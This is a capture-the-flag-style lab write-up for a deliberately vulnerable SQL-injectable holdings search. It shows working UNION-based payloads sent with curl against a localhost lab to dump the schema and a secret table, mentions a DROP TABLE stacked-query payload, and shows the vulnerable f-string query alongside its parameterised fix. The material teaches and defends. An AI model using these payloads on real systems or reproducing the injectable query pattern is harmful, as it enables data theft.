# 1. Vault Search: SQL injection

**Class:** CWE-89, SQL injection · **Endpoint:** `GET /holdings?q=`

## Recon

The search filters your holdings by symbol. A single quote breaks it, and the
error comes back verbatim:

```bash
curl -s -b jar "http://127.0.0.1:8765/holdings?q='"
# Database error: unrecognized token: "'"
```

An unbalanced quote that reaches the parser means the input is part of the SQL
text, not a value bound to it.

## Exploit

The search returns four columns (symbol, name, units, price), so a `UNION`
needs four. SQLite lists its tables in `sqlite_master`:

```bash
curl -s -b jar -G http://127.0.0.1:8765/holdings \
  --data-urlencode "q=' UNION SELECT name, sql, 0, 0 FROM sqlite_master -- "
```

That shows a `vault (id, label, secret)` table. Read it:

```bash
curl -s -b jar -G http://127.0.0.1:8765/holdings \
  --data-urlencode "q=' UNION SELECT label, secret, 0, 0 FROM vault -- "
# ... <td>sqli</td><td>SSLAB{sqli-…}</td> ...
```

The trailing `-- ` comments out the rest of the original query (`%'`). Stacked
queries such as `'; DROP TABLE vault; --` fail, because Python's
`sqlite3.execute()` runs one statement only, so this bug can read but not write.
The same `UNION` reaches the `accounts` table too, which gives away challenge 5
by another route.

## Root cause

```python
sql = (
    "SELECT symbol, name, units, price FROM holdings"
    f" WHERE household_id = {household} AND symbol LIKE '%{query}%'"
)
```

The query is built with an f-string, so the database cannot tell code from data.

## Fix

Bind the value. The wildcards go into the parameter, not the SQL:

```python
self.db.execute(
    "SELECT symbol, name, units, price FROM holdings"
    " WHERE household_id = ? AND symbol LIKE ?",
    (household, f"%{query}%"),
)
```

Also stop sending raw database errors to the client. They make this kind of
recon much faster.

## In the real StonkSmith

Every query in [`etc/broker_db.py`](../../src/stonksmith/etc/broker_db.py) goes
through SQLAlchemy with bound parameters. The few places where ruff's `S608`
rule sees string-built SQL (in `broker_db.py` and `backup.py`) each carry a `noqa` saying that the SQL text is fixed
and every value is bound. Ruff's bandit rules (`S`) are a CI gate, so a new
f-string query fails the build. The lab is the only place in the repository
where they are switched off.
